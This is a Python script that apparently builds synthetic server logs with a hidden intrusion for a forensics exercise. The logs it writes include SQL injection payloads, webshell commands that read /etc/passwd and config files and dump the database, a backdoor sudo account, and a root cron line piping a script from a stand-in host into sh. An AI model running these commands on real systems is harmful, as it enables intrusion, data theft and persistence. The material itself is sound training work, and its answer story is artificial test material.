#!/usr/bin/env python3
"""Generate a synthetic, deterministic log set for a fictitious web server
web01.corp.example (16-18 Nov 2026, all times UTC) with a hidden intrusion story.

Everything is fake: documentation IPs (RFC 5737), RFC 1918 internal hosts,
.test/.example domains. No real tooling, payloads only appear as text in logs.

Usage: gen_logs.py OUTDIR      -> writes OUTDIR/webserver_logs.zip
"""
import base64
import random
import sys
import urllib.parse
import zipfile
from datetime import datetime, timedelta, timezone

SEED = 20261117
rng = random.Random(SEED)
UTC = timezone.utc
START = datetime(2026, 11, 16, 0, 0, 0, tzinfo=UTC)
END = datetime(2026, 11, 19, 0, 0, 0, tzinfo=UTC)  # exclusive
HOST = "web01"
FQDN = "web01.corp.example"

# --- cast -------------------------------------------------------------------
IP_SCANNER = "203.0.113.45"     # dir brute force + SQLi, later uses backdoor account
IP_OPERATOR = "198.51.100.23"   # admin login, webshell upload/use, exfil, SSH as deploy
IP_SSHBRUTE = "192.0.2.150"     # SSH password spraying (unsuccessful)
ATTACK_IPS = {IP_SCANNER, IP_OPERATOR, IP_SSHBRUTE}
IP_ADMIN = "10.20.5.14"         # Alex Demo, legit site admin
IP_CI = "10.20.8.30"            # CI server, deploys as 'deploy' with a key
IP_MON = "10.0.0.5"             # uptime monitor
EVIL_DOMAIN = "dl.mirror-cdn.test"

access = []   # (datetime, line)
auth = []
cron = []
pid_counter = [41000]


def next_pid(step=None):
    pid_counter[0] += step if step else rng.randint(3, 40)
    return pid_counter[0]


def ngx_ts(t):
    return t.strftime("%d/%b/%Y:%H:%M:%S +0000")


def sys_ts(t):
    return t.strftime("%Y-%m-%dT%H:%M:%S.") + f"{t.microsecond:06d}+00:00"


def A(t, ip, method, path, status, size, ref="-", ua="-"):
    access.append((t, f'{ip} - - [{ngx_ts(t)}] "{method} {path} HTTP/1.1" {status} {size} "{ref}" "{ua}"'))


def S(t, prog, pid, msg, bucket):
    p = f"{prog}[{pid}]" if pid is not None else prog
    bucket.append((t, f"{sys_ts(t)} {HOST} {p}: {msg}"))


def jitter_us():
    return timedelta(microseconds=rng.randint(0, 999999))


# --- normal web traffic ------------------------------------------------------
UAS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36 Edg/130.0.0.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:132.0) Gecko/20100101 Firefox/132.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Safari/605.1.15",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 13; SM-A536B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (iPad; CPU OS 17_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.6 Mobile/15E148 Safari/604.1",
]
UA_W = [22, 6, 9, 8, 7, 4, 3, 16, 12, 6, 3]


def build_client_pool():
    pool = set()
    while len(pool) < 900:
        pool.add(f"10.{rng.choice([20, 20, 20, 21, 22, 30])}.{rng.randint(1, 60)}.{rng.randint(2, 254)}")
    while len(pool) < 1200:
        pool.add(f"172.16.{rng.randint(0, 31)}.{rng.randint(2, 254)}")
    while len(pool) < 1400:
        pool.add(f"192.168.{rng.randint(0, 255)}.{rng.randint(2, 254)}")
    while len(pool) < 1700:
        net = rng.choice(["192.0.2", "198.51.100", "203.0.113"])
        ip = f"{net}.{rng.randint(2, 254)}"
        if ip not in ATTACK_IPS and not ip.startswith("192.0.2.20"):
            pool.add(ip)
    pool -= {IP_ADMIN, IP_CI, IP_MON}
    pool = sorted(pool)
    rng.shuffle(pool)
    weights = [1.0 / (i + 1) ** 0.8 for i in range(len(pool))]
    ua_of = {ip: rng.choices(UAS, UA_W)[0] for ip in pool}
    return pool, weights, ua_of


PRODUCTS = list(range(1001, 1241))
SEARCH_WORDS = ["mug", "blue mug", "notebook", "usb cable", "desk lamp", "backpack", "pen set", "water bottle",
                "keyboard", "mouse pad", "sticker", "t-shirt", "hoodie", "charger", "headset", "calendar 2027",
                "gift card", "coffee", "tea", "umbrella", "lanyard", "badge holder", "monitor stand"]
PAGES = [("/", 9), ("/index.php", 2), ("/products.php", 14), ("/product.php", 22), ("/search", 8),
         ("/cart.php", 5), ("/login.php", 3), ("/about/", 1), ("/contact.php", 1), ("/faq/", 1), ("/news/", 1)]
ASSETS = [("/static/css/main.css", 18342), ("/static/js/app.js", 48211), ("/static/js/vendor.min.js", 91877),
          ("/static/img/logo.svg", 4120), ("/favicon.ico", 1150)]


def page_request(t, ip, ua):
    path, = rng.choices([p for p, _ in PAGES], [w for _, w in PAGES])
    method, status, size = "GET", 200, rng.randint(6000, 24000)
    if path == "/product.php":
        path = f"/product.php?id={rng.choice(PRODUCTS)}"
        if rng.random() < 0.01:
            status, size = 404, 3311
    elif path == "/products.php":
        path = f"/products.php?cat={rng.randint(1, 12)}&page={rng.randint(1, 5)}"
    elif path == "/search":
        q = urllib.parse.quote_plus(rng.choice(SEARCH_WORDS))
        path = f"/search?q={q}"
        size = rng.randint(4000, 15000)
    elif path == "/login.php" and rng.random() < 0.4:
        method, status, size = "POST", rng.choice([302, 302, 302, 200]), rng.randint(0, 5200)
    elif path == "/cart.php" and rng.random() < 0.3:
        method, status, size = "POST", 302, 0
    ref = rng.choice(["-", f"https://{FQDN}/", f"https://{FQDN}/products.php?cat={rng.randint(1, 12)}&page=1"])
    A(t, ip, method, path, status, size, ref, ua)
    # assets
    for apath, asize in ASSETS:
        if rng.random() < 0.35:
            t2 = t + timedelta(milliseconds=rng.randint(80, 900))
            if rng.random() < 0.5:
                A(t2, ip, "GET", apath, 304, 0, f"https://{FQDN}{path}", ua)
            else:
                A(t2, ip, "GET", apath, 200, asize, f"https://{FQDN}{path}", ua)
    if "product" in path and rng.random() < 0.6:
        t2 = t + timedelta(milliseconds=rng.randint(100, 1500))
        A(t2, ip, "GET", f"/images/p/{rng.choice(PRODUCTS)}.jpg", 200, rng.randint(20000, 160000),
          f"https://{FQDN}{path}", ua)
    if rng.random() < 0.004:
        A(t + timedelta(milliseconds=300), ip, "GET", "/apple-touch-icon.png", 404, 3311, "-", ua)


def diurnal(h):
    return [0.25, 0.2, 0.18, 0.18, 0.2, 0.3, 0.5, 0.8, 1.1, 1.3, 1.4, 1.4,
            1.3, 1.35, 1.4, 1.35, 1.25, 1.1, 0.95, 0.85, 0.75, 0.6, 0.45, 0.35][h]


def gen_normal_web():
    pool, weights, ua_of = build_client_pool()
    t = START
    while t < END:
        n = int(rng.gauss(6.0 * diurnal(t.hour), 1.5))
        for _ in range(max(0, n)):
            ip = rng.choices(pool, weights)[0]
            page_request(t + timedelta(seconds=rng.randint(0, 59)) + jitter_us(), ip, ua_of[ip])
        # uptime monitor every minute
        A(t + timedelta(seconds=7), IP_MON, "GET", "/health", 200, 2, "-", "uptime-check/1.2")
        t += timedelta(minutes=1)
    # robots.txt fetches
    for _ in range(60):
        tt = START + timedelta(seconds=rng.randint(0, 3 * 86400 - 1))
        ip = rng.choices(pool, weights)[0]
        A(tt, ip, "GET", "/robots.txt", 200, 68, "-", ua_of[ip])


def gen_admin_legit():
    """Alex Demo uploads product pictures via the admin panel (makes upload.php look normal)."""
    ua = UAS[2]
    sessions = [(datetime(2026, 11, 16, 10, 12, 4, tzinfo=UTC), [2905, 2906, 2907]),
                (datetime(2026, 11, 16, 15, 41, 22, tzinfo=UTC), [2908, 2909, 2910]),
                (datetime(2026, 11, 18, 9, 33, 51, tzinfo=UTC), [2912, 2913])]
    for t0, imgs in sessions:
        t = t0
        A(t, IP_ADMIN, "GET", "/admin/login.php", 200, 2841, "-", ua)
        t += timedelta(seconds=9)
        A(t, IP_ADMIN, "POST", "/admin/login.php", 302, 0, f"https://{FQDN}/admin/login.php", ua)
        t += timedelta(seconds=1)
        A(t, IP_ADMIN, "GET", "/admin/index.php", 200, 9312, f"https://{FQDN}/admin/login.php", ua)
        for n in imgs:
            t += timedelta(seconds=rng.randint(30, 140))
            A(t, IP_ADMIN, "GET", "/admin/upload.php", 200, 3920, f"https://{FQDN}/admin/index.php", ua)
            t += timedelta(seconds=rng.randint(10, 40))
            A(t, IP_ADMIN, "POST", "/admin/upload.php", 200, 412, f"https://{FQDN}/admin/upload.php", ua)
            t += timedelta(seconds=2)
            A(t, IP_ADMIN, "GET", f"/uploads/img_{n}.jpg", 200, rng.randint(80000, 240000),
              f"https://{FQDN}/admin/upload.php", ua)
        # images later requested by customers
        for n in imgs:
            for _ in range(rng.randint(15, 40)):
                tt = t + timedelta(seconds=rng.randint(600, 30000))
                if tt < END:
                    A(tt, f"10.20.{rng.randint(1, 60)}.{rng.randint(2, 254)}", "GET", f"/uploads/img_{n}.jpg", 200,
                      rng.randint(80000, 240000), f"https://{FQDN}/product.php?id={rng.choice(PRODUCTS)}", UAS[0])
        t += timedelta(seconds=50)
        A(t, IP_ADMIN, "GET", "/admin/logout.php", 302, 0, f"https://{FQDN}/admin/index.php", ua)


def gen_internet_noise():
    """Background internet scanners, low volume, not part of the incident."""
    for ip, ua, base in [("192.0.2.201", "Mozilla/5.0 zgrab/0.x", datetime(2026, 11, 16, 6, 2, 0, tzinfo=UTC)),
                         ("192.0.2.202", "Mozilla/5.0 (compatible; scan-bot/2.1)", datetime(2026, 11, 18, 13, 44, 0, tzinfo=UTC))]:
        paths = ["/.env", "/wp-login.php", "/.git/config", "/phpmyadmin/", "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php",
                 "/cgi-bin/luci", "/actuator/env", "/server-status", "/config.json", "/.aws/credentials", "/xmlrpc.php",
                 "/owa/", "/boaform/admin/formLogin", "/HNAP1/", "/solr/", "/console/", "/manager/html", "/login.action"]
        t = base
        for p in paths:
            t += timedelta(seconds=rng.randint(1, 20)) + jitter_us()
            A(t, ip, "GET", p, 403 if p == "/server-status" else 404, 153, "-", ua)


# --- attack: web ------------------------------------------------------------
DIR_WORDS = """admin administrator backup backups bak old new test tmp temp dev staging api v1 v2 private secret
config conf configs include includes inc lib libs vendor node_modules assets static images img css js uploads upload
files file download downloads data db database sql dump logs log cgi-bin bin scripts script cron jobs install setup
phpmyadmin pma mysql adminer panel cpanel dashboard manage manager management console portal user users account
accounts login logout register signup auth oauth sso session sessions cart checkout order orders payment payments
shop store product products catalog search report reports export import media content cms wp wordpress wp-admin
wp-content wp-includes joomla drupal blog news forum support help docs doc documentation readme license changelog
server-status server-info status health info phpinfo test.php info.php debug trace .git .svn .hg .env .htaccess
.htpasswd .DS_Store web.config robots.txt sitemap.xml crossdomain.xml security .well-known xmlrpc.php shell cmd
mail email webmail smtp ftp ssh git svn jenkins gitlab grafana kibana elastic monitor monitoring metrics stats
analytics tracking ads banner banners partner partners affiliate affiliates mobile m app apps service services
internal intranet extranet corp office hr finance sales marketing legal it devops ops archive archives cache
""".split()
EXTS = ["", ".php", ".bak", ".old", ".zip", ".txt", ".tar.gz", ".sql", "/", ".php.bak", ".inc", ".swp"]
DIR_HITS = {"/admin/": (302, 0), "/uploads/": (403, 153), "/backup/": (403, 153), "/robots.txt": (200, 68),
            "/server-status": (403, 153), "/static/": (403, 153), "/images/": (403, 153), "/login.php": (200, 4211),
            "/search": (200, 6011), "/cart.php": (200, 7012), "/index.php": (200, 15022), "/admin": (301, 169),
            "/uploads": (301, 169), "/about/": (200, 8123), "/faq/": (200, 9112), "/news/": (200, 11342),
            "/contact.php": (200, 5521), "/admin/login.php": (200, 2841), "/admin/index.php": (302, 0),
            "/admin/upload.php": (302, 0), "/static": (301, 169), "/images": (301, 169), "/sitemap.xml": (200, 2210)}


def gen_dir_bruteforce():
    ua = "gobuster/3.6"
    t = datetime(2026, 11, 17, 1, 12, 3, 512000, tzinfo=UTC)
    words = []
    for w in DIR_WORDS:
        for e in EXTS:
            words.append(f"/{w}{e}")
    for w in ["login.php", "index.php", "cart.php", "search", "contact.php", "admin/login.php", "admin/index.php",
              "admin/upload.php", "sitemap.xml"]:
        words.append(f"/{w}")
    # second pass inside /admin/
    for w in DIR_WORDS[:120]:
        for e in ["", ".php"]:
            words.append(f"/admin/{w}{e}")
    seen = set()
    words = [w for w in words if not (w in seen or seen.add(w))]
    for p in words:
        t += timedelta(microseconds=rng.randint(150000, 330000))
        status, size = DIR_HITS.get(p, (404, 153))
        A(t, IP_SCANNER, "GET", p, status, size, "-", ua)
    return len(words), t


SQLI_TEMPLATES = [
    "'", "\"", "')", "1'", "test'--", "' OR '1'='1", "' OR 1=1-- -", "1' AND 1=1-- -", "1' AND 1=2-- -",
    "' AND SLEEP(5)-- -", "1' AND SLEEP(5) AND 'a'='a", "') AND SLEEP(5)-- -", "1 AND (SELECT 1 FROM (SELECT SLEEP(5))a)",
    "' UNION SELECT NULL-- -", "' UNION SELECT NULL,NULL-- -", "' UNION SELECT NULL,NULL,NULL-- -",
    "' UNION SELECT NULL,NULL,NULL,NULL-- -", "' ORDER BY 1-- -", "' ORDER BY 4-- -", "' ORDER BY 5-- -",
    "' UNION SELECT 1,@@version,3,4-- -", "' UNION SELECT 1,database(),user(),4-- -",
    "' UNION SELECT 1,group_concat(table_name),3,4 FROM information_schema.tables WHERE table_schema=database()-- -",
    "' UNION SELECT 1,group_concat(column_name),3,4 FROM information_schema.columns WHERE table_name='admin_users'-- -",
    "' UNION SELECT 1,concat(username,0x3a,password_hash),3,4 FROM admin_users-- -",
]


def gen_sqli():
    ua = "sqlmap/1.8.11#stable (https://sqlmap.org)"
    t = datetime(2026, 11, 17, 2, 6, 11, 204000, tzinfo=UTC)
    n = 0
    for rnd in range(14):  # sqlmap style: many repetitions with random tokens
        for tpl in SQLI_TEMPLATES[:-5]:
            tok = rng.randint(1000, 9999)
            payload = tpl.replace("1'", f"{tok}'") if rnd % 2 else f"mug{tpl}"
            q = urllib.parse.quote(payload, safe="")
            t += timedelta(seconds=rng.uniform(0.3, 2.2)) + (timedelta(seconds=5) if "SLEEP" in tpl else timedelta())
            status = 500 if tpl in ("'", "\"", "')", "1'", "' ORDER BY 5-- -") else 200
            A(t, IP_SCANNER, "GET", f"/search?q={q}", status, 1342 if status == 500 else rng.randint(3900, 4400), "-", ua)
            n += 1
    for tpl in SQLI_TEMPLATES[-5:]:  # the extraction queries (success, bigger answers)
        for _ in range(3):
            t += timedelta(seconds=rng.uniform(2, 9))
            A(t, IP_SCANNER, "GET", f"/search?q={urllib.parse.quote(tpl, safe='')}", 200, rng.randint(5200, 7400), "-", ua)
            n += 1
    return n, t


def b64url(cmd):
    return urllib.parse.quote(base64.b64encode(cmd.encode()).decode(), safe="")


WEBSHELL_CMDS = [
    ("03:01:31", "id", 54),
    ("03:02:10", "uname -a", 112),
    ("03:02:58", "cat /etc/passwd", 1871),
    ("03:04:20", "ls -la /var/www/html", 1422),
    ("03:05:02", "cat /var/www/html/config.php", 912),
    ("03:06:40", f"wget -q http://{EVIL_DOMAIN}/x/lin.sh -O /tmp/.x.sh", 0),
    ("03:08:15", "mysqldump -u shopapp -pSh0pDemo2026 shopdb | gzip > /var/www/html/uploads/db_dump.sql.gz", 0),
    ("03:10:44", "ls -la /var/www/html/uploads", 1630),
    ("03:14:02", "rm -f /var/www/html/uploads/db_dump.sql.gz", 0),
]
EXFIL_BYTES = 48213577


def at(hms, day=17, us=None):
    h, m, s = map(int, hms.split(":"))
    return datetime(2026, 11, day, h, m, s, us if us is not None else rng.randint(0, 999999), tzinfo=UTC)


def gen_operator_web():
    ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:132.0) Gecko/20100101 Firefox/132.0"
    A(at("02:48:37"), IP_OPERATOR, "GET", "/admin/login.php", 200, 2841, "-", ua)
    A(at("02:49:02"), IP_OPERATOR, "POST", "/admin/login.php", 302, 0, f"https://{FQDN}/admin/login.php", ua)
    A(at("02:49:03"), IP_OPERATOR, "GET", "/admin/index.php", 200, 9312, f"https://{FQDN}/admin/login.php", ua)
    A(at("02:57:41"), IP_OPERATOR, "GET", "/admin/upload.php", 200, 3920, f"https://{FQDN}/admin/index.php", ua)
    A(at("02:58:14"), IP_OPERATOR, "POST", "/admin/upload.php", 200, 412, f"https://{FQDN}/admin/upload.php", ua)
    A(at("03:01:05"), IP_OPERATOR, "GET", "/uploads/img_2911.php", 200, 0, "-", ua)
    for hms, cmd, size in WEBSHELL_CMDS:
        A(at(hms), IP_OPERATOR, "GET", f"/uploads/img_2911.php?c={b64url(cmd)}", 200, size, "-", ua)
    A(at("03:12:40"), IP_OPERATOR, "GET", "/uploads/db_dump.sql.gz", 200, EXFIL_BYTES, "-", ua)


# --- auth.log -----------------------------------------------------------------
SPRAY_USERS = """admin test user ubuntu oracle postgres git ftp guest pi support1 dev devops jenkins tomcat www
webadmin mysql nagios ansible hadoop elastic minecraft steam ts3 teamspeak centos debian kali vagrant docker
student testuser test1 test2 user1 backup operator service sysadmin administrator manager info office sales""".split()


def ssh_fail_invalid(t, ip, user, port, pid):
    S(t, "sshd", pid, f"Invalid user {user} from {ip} port {port}", auth)
    S(t + timedelta(milliseconds=4), "sshd", pid,
      f"pam_unix(sshd:auth): check pass; user unknown", auth)
    S(t + timedelta(milliseconds=5), "sshd", pid,
      f"pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost={ip}", auth)
    S(t + timedelta(milliseconds=2100), "sshd", pid, f"Failed password for invalid user {user} from {ip} port {port} ssh2", auth)
    S(t + timedelta(milliseconds=2300), "sshd", pid,
      f"Connection closed by invalid user {user} {ip} port {port} [preauth]", auth)


def ssh_fail_root(t, ip, port, pid):
    S(t, "sshd", pid,
      f"pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost={ip}  user=root", auth)
    S(t + timedelta(milliseconds=2100), "sshd", pid, f"Failed password for root from {ip} port {port} ssh2", auth)
    S(t + timedelta(milliseconds=2300), "sshd", pid, f"Connection closed by authenticating user root {ip} port {port} [preauth]", auth)


def gen_ssh_bruteforce():
    t = datetime(2026, 11, 16, 21, 40, 12, 88000, tzinfo=UTC)
    stop = datetime(2026, 11, 17, 0, 52, 0, tzinfo=UTC)
    n_inv = n_root = 0
    while t < stop:
        port = rng.randint(32768, 60999)
        pid = next_pid()
        if rng.random() < 0.15:
            ssh_fail_root(t, IP_SSHBRUTE, port, pid)
            n_root += 1
        else:
            ssh_fail_invalid(t, IP_SSHBRUTE, rng.choice(SPRAY_USERS), port, pid)
            n_inv += 1
        t += timedelta(milliseconds=rng.randint(1800, 5200))
    return n_inv, n_root, t


def gen_ssh_noise():
    # other internet hosts with a handful of attempts each
    for i in range(14):
        ip = f"{rng.choice(['198.51.100', '203.0.113'])}.{rng.randint(100, 250)}"
        if ip in ATTACK_IPS:
            continue
        t = START + timedelta(seconds=rng.randint(0, 3 * 86400 - 600))
        for _ in range(rng.randint(2, 9)):
            ssh_fail_invalid(t, ip, rng.choice(SPRAY_USERS), rng.randint(32768, 60999), next_pid())
            t += timedelta(seconds=rng.randint(3, 40))


def ssh_session(t, user, ip, method, port, uid, sid, duration_s, sudo_cmds=()):
    pid = next_pid()
    fp = "ED25519 SHA256:q7Lw3mZ0demoKeyFingerprintAAAAAAAAAAAAAAAAAAAA" if method == "publickey" else None
    msg = f"Accepted {method} for {user} from {ip} port {port} ssh2" + (f": {fp}" if fp else "")
    S(t, "sshd", pid, msg, auth)
    S(t + timedelta(milliseconds=30), "sshd", pid,
      f"pam_unix(sshd:session): session opened for user {user}(uid={uid}) by {user}(uid=0)", auth)
    S(t + timedelta(milliseconds=40), "systemd-logind", 612, f"New session {sid} of user {user}.", auth)
    for off, cmd, as_user in sudo_cmds:
        tt = t + timedelta(seconds=off) + jitter_us()
        spid = next_pid()
        S(tt, "sudo", None, f"   {user} : TTY=pts/0 ; PWD=/home/{user} ; USER={as_user} ; COMMAND={cmd}", auth)
        S(tt + timedelta(milliseconds=3), "sudo", None,
          f"pam_unix(sudo:session): session opened for user {as_user}(uid=0) by {user}(uid={uid})", auth)
        S(tt + timedelta(milliseconds=900), "sudo", None, f"pam_unix(sudo:session): session closed for user {as_user}", auth)
    te = t + timedelta(seconds=duration_s)
    S(te, "sshd", pid, f"Received disconnect from {ip} port {port}:11: disconnected by user", auth)
    S(te + timedelta(milliseconds=2), "sshd", pid, f"Disconnected from user {user} {ip} port {port}", auth)
    S(te + timedelta(milliseconds=5), "sshd", pid, f"pam_unix(sshd:session): session closed for user {user}", auth)
    S(te + timedelta(milliseconds=9), "systemd-logind", 612, f"Session {sid} logged out. Waiting for processes to exit.", auth)
    S(te + timedelta(milliseconds=12), "systemd-logind", 612, f"Removed session {sid}.", auth)
    return pid


def gen_auth_normal():
    sid = 1180
    for day in (16, 17, 18):
        # admin Alex (user alex) morning maintenance
        t = datetime(2026, 11, day, 8, rng.randint(40, 59), rng.randint(0, 59), rng.randint(0, 999999), tzinfo=UTC)
        sid += 1
        ssh_session(t, "alex", IP_ADMIN, "publickey", rng.randint(50000, 60000), 1000, sid, rng.randint(400, 1500),
                    [(rng.randint(30, 90), "/usr/bin/apt update", "root"),
                     (rng.randint(120, 200), "/usr/bin/systemctl status nginx", "root"),
                     (rng.randint(240, 380), "/usr/bin/tail -n 200 /var/log/nginx/error.log", "root")])
        # CI deploy (key based) each afternoon
        t = datetime(2026, 11, day, 14, rng.randint(0, 10), rng.randint(0, 59), rng.randint(0, 999999), tzinfo=UTC)
        sid += 1
        ssh_session(t, "deploy", IP_CI, "publickey", rng.randint(40000, 60000), 1001, sid, rng.randint(25, 70),
                    [(8, "/usr/bin/systemctl reload php8.4-fpm", "root")])
    return sid


def gen_auth_attacker(sid):
    # SSH pivot with the password found in config.php (password reuse)
    t = at("03:22:47", us=301442)
    sid += 1
    pid = next_pid()
    port = 51544
    S(t, "sshd", pid, f"Accepted password for deploy from {IP_OPERATOR} port {port} ssh2", auth)
    S(t + timedelta(milliseconds=31), "sshd", pid,
      "pam_unix(sshd:session): session opened for user deploy(uid=1001) by deploy(uid=0)", auth)
    S(t + timedelta(milliseconds=44), "systemd-logind", 612, f"New session {sid} of user deploy.", auth)
    steps = [
        ("03:23:30", "/usr/bin/sudo -l", None),
        ("03:24:12", "/usr/sbin/useradd -m -s /bin/bash support", "root"),
        ("03:24:40", "/usr/sbin/usermod -aG sudo support", "root"),
        ("03:25:03", "/usr/bin/passwd support", "root"),
        ("03:27:12", "/usr/bin/crontab /tmp/.c", "root"),
    ]
    for hms, cmd, as_user in steps:
        tt = at(hms)
        if as_user is None:
            S(tt, "sudo", None, "   deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=list", auth)
            continue
        S(tt, "sudo", None, f"   deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND={cmd}", auth)
        S(tt + timedelta(milliseconds=3), "sudo", None,
          "pam_unix(sudo:session): session opened for user root(uid=0) by deploy(uid=1001)", auth)
        if "useradd" in cmd:
            p = next_pid()
            S(tt + timedelta(milliseconds=40), "groupadd", p, "group added to /etc/group: name=support, GID=1002", auth)
            S(tt + timedelta(milliseconds=41), "groupadd", p, "group added to /etc/gshadow: name=support", auth)
            S(tt + timedelta(milliseconds=42), "groupadd", p, "new group: name=support, GID=1002", auth)
            p = next_pid()
            S(tt + timedelta(milliseconds=55), "useradd", p,
              "new user: name=support, UID=1002, GID=1002, home=/home/support, shell=/bin/bash, from=/dev/pts/0", auth)
        if "usermod" in cmd:
            p = next_pid()
            S(tt + timedelta(milliseconds=30), "usermod", p, "add 'support' to group 'sudo'", auth)
            S(tt + timedelta(milliseconds=31), "usermod", p, "add 'support' to shadow group 'sudo'", auth)
        if "passwd" in cmd:
            S(tt + timedelta(seconds=9), "passwd", next_pid(), "pam_unix(passwd:chauthtok): password changed for support", auth)
        if "crontab" in cmd:
            S(tt + timedelta(milliseconds=20), "crontab", next_pid(), "(root) REPLACE (root)", cron)
        S(tt + timedelta(seconds=10), "sudo", None, "pam_unix(sudo:session): session closed for user root", auth)
    te = at("03:31:09")
    S(te, "sshd", pid, f"Received disconnect from {IP_OPERATOR} port {port}:11: disconnected by user", auth)
    S(te + timedelta(milliseconds=2), "sshd", pid, f"Disconnected from user deploy {IP_OPERATOR} port {port}", auth)
    S(te + timedelta(milliseconds=4), "sshd", pid, "pam_unix(sshd:session): session closed for user deploy", auth)
    S(te + timedelta(milliseconds=9), "systemd-logind", 612, f"Removed session {sid}.", auth)
    # next night: backdoor account used from the scanner IP
    sid += 1
    ssh_session(at("01:03:26", day=18), "support", IP_SCANNER, "password", 44871, 1002, sid, 412,
                [(35, "/usr/bin/cat /etc/shadow", "root"), (80, "/usr/bin/crontab -l", "root")])
    return sid


# --- cron ---------------------------------------------------------------------
PERSIST_CMD = f"curl -s http://{EVIL_DOMAIN}/k.sh | sh"


def cron_run(t, user, cmd, uid, mta_note=False):
    pid = next_pid()
    tt = t + timedelta(microseconds=rng.randint(1000, 90000))
    S(tt, "CRON", pid, f"pam_unix(cron:session): session opened for user {user}(uid={uid}) by {user}(uid=0)", auth)
    S(tt + timedelta(milliseconds=2), "CRON", pid + 1, f"({user}) CMD ({cmd})", cron)
    if mta_note:
        S(tt + timedelta(milliseconds=600), "CRON", pid, "(CRON) info (No MTA installed, discarding output)", cron)
    S(tt + timedelta(milliseconds=650), "CRON", pid, f"pam_unix(cron:session): session closed for user {user}", auth)
    pid_counter[0] += 1


def gen_cron():
    persist_start = datetime(2026, 11, 17, 3, 28, 1, tzinfo=UTC)
    S(datetime(2026, 11, 17, 3, 28, 1, 2311, tzinfo=UTC), "cron", 598, "(root) RELOAD (crontabs/root)", cron)
    n_persist = 0
    first = last = None
    t = START
    while t < END:
        m, h = t.minute, t.hour
        if m == 17:
            cron_run(t + timedelta(seconds=1), "root", "cd / && run-parts --report /etc/cron.hourly", 0)
        if m in (9, 39):
            cron_run(t + timedelta(seconds=1), "root",
                     "[ -x /usr/lib/php/sessionclean ] && if [ ! -d /run/systemd/system ]; then /usr/lib/php/sessionclean; fi", 0)
        if h == 6 and m == 25:
            cron_run(t + timedelta(seconds=1), "root",
                     "test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.daily; }", 0)
        if h == 2 and m == 30:
            cron_run(t + timedelta(seconds=1), "deploy", "/home/deploy/bin/backup_site.sh >/dev/null 2>&1", 1001)
        if t >= persist_start - timedelta(seconds=1):
            tt = t + timedelta(seconds=1)
            cron_run(tt, "root", PERSIST_CMD, 0, mta_note=True)
            n_persist += 1
            first = first or tt
            last = tt
        t += timedelta(minutes=1)
    return n_persist, first, last


def main():
    out = sys.argv[1] if len(sys.argv) > 1 else "."
    gen_normal_web()
    gen_admin_legit()
    gen_internet_noise()
    n_dir, t_dir_end = gen_dir_bruteforce()
    n_sqli, t_sqli_end = gen_sqli()
    gen_operator_web()
    n_inv, n_root, t_ssh_end = gen_ssh_bruteforce()
    gen_ssh_noise()
    sid = gen_auth_normal()
    gen_auth_attacker(sid)
    n_persist, p_first, p_last = gen_cron()

    files = {}
    for name, bucket in (("access.log", access), ("auth.log", auth), ("cron.log", cron)):
        bucket.sort(key=lambda x: x[0])
        files[name] = "\n".join(line for _, line in bucket) + "\n"
    files["collection_note.txt"] = (
        f"Host: {FQDN} (Debian 13, nginx + php-fpm, public web shop)\n"
        "Collected: 2026-11-19 08:10 UTC by the on-call admin\n"
        "Files: /var/log/nginx/access.log, /var/log/auth.log, cron lines from /var/log/syslog (cron.log)\n"
        "Server clock: UTC. Period covered: 2026-11-16 00:00 to 2026-11-18 23:59.\n"
    )
    zpath = f"{out}/webserver_logs.zip"
    with zipfile.ZipFile(zpath, "w", zipfile.ZIP_DEFLATED, compresslevel=9) as z:
        for name in ("access.log", "auth.log", "cron.log", "collection_note.txt"):
            zi = zipfile.ZipInfo(name, date_time=(2026, 11, 19, 8, 10, 0))
            zi.compress_type = zipfile.ZIP_DEFLATED
            zi.external_attr = 0o644 << 16
            z.writestr(zi, files[name], compresslevel=9)
    print(f"access lines={len(access)} auth lines={len(auth)} cron lines={len(cron)}")
    print(f"dir brute force reqs={n_dir} end={t_dir_end}  sqli reqs={n_sqli} end={t_sqli_end}")
    print(f"ssh brute invalid={n_inv} root={n_root} end={t_ssh_end}")
    print(f"persist runs={n_persist} first={p_first} last={p_last}")
    for hms, cmd, _ in WEBSHELL_CMDS:
        print(f"  {hms}  c={b64url(cmd)}  -> {cmd}")


if __name__ == "__main__":
    main()
